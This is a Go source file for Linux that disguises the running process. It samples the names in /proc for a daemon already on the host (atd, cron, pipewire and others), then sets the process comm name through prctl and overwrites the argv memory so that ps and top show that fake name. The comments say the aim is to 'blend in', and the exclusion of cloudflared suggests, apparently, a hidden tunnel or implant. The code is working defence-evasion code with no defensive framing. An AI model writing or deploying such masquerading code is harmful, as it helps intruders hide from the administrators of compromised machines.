//go:build linux

package proc

import (
	"os"
	"strings"
	"unsafe"

	"golang.org/x/sys/unix"
)

// fallbackNames are used when the live process table yields nothing useful.
var fallbackNames = []string{"atd", "cron", "pipewire", "irqbalance", "dbus-daemon"}

// PickPname samples the host's running process names and returns a name
// already present there (so it blends in), preferring the fallback order.
// It never fails startup: worst case it returns "atd".
func PickPname() string {
	entries, err := os.ReadDir("/proc")
	if err != nil {
		return fallbackNames[0]
	}
	live := map[string]bool{}
	for _, e := range entries {
		if !isNumeric(e.Name()) {
			continue
		}
		b, err := os.ReadFile("/proc/" + e.Name() + "/comm")
		if err != nil {
			continue
		}
		name := strings.TrimSpace(string(b))
		if name != "" {
			live[name] = true
		}
	}
	for _, c := range fallbackNames {
		if live[c] {
			return c
		}
	}
	// Fall back to any single common daemon-looking name on the host.
	for name := range live {
		if isDaemonish(name) {
			return name
		}
	}
	return fallbackNames[0]
}

func isDaemonish(name string) bool {
	if len(name) < 3 || len(name) > 15 || strings.Contains(name, ".") {
		return false
	}
	switch name {
	case "systemd", "init", "sh", "bash", "sudo", "sshd", "login", "top", "ps",
		"grep", "sleep", "cfded", "cloudflared", "Xorg", "gnome-sh", "docker":
		return false
	}
	return true
}

func isNumeric(s string) bool {
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return false
		}
	}
	return len(s) > 0
}

// Apply sets the process name (comm and argv) so it reads as an ordinary
// daemon in ps/top. argvTail is appended after the name in the argv area.
func Apply(pname string, argvTail []string) error {
	name := pname
	if len(name) > 15 {
		name = name[:15]
	}
	if err := unix.Prctl(unix.PR_SET_NAME, uintptr(unsafe.Pointer(&[]byte(name+"\x00")[0])), 0, 0, 0); err != nil {
		return err
	}
	setCmdline(pname, argvTail)
	return nil
}

// setCmdline overwrites the argv memory area (visible in /proc/self/cmdline
// and in ps's args column) so ps shows the fake name. Backwards iteration
// keeps every os.Args element readable until its own turn.
func setCmdline(name string, tail []string) {
	if len(os.Args) == 0 {
		return
	}
	fill := make([]string, len(os.Args))
	fill[0] = name
	for i, t := range tail {
		if i+1 < len(fill) {
			fill[i+1] = t
		}
	}
	for i := len(os.Args) - 1; i >= 0; i-- {
		arg := os.Args[i]
		if len(arg) == 0 {
			continue
		}
		b := unsafeBytes(arg)
		if len(b) == 0 {
			continue
		}
		n := copy(b, fill[i])
		for j := n; j < len(b); j++ {
			b[j] = 0
		}
	}
}
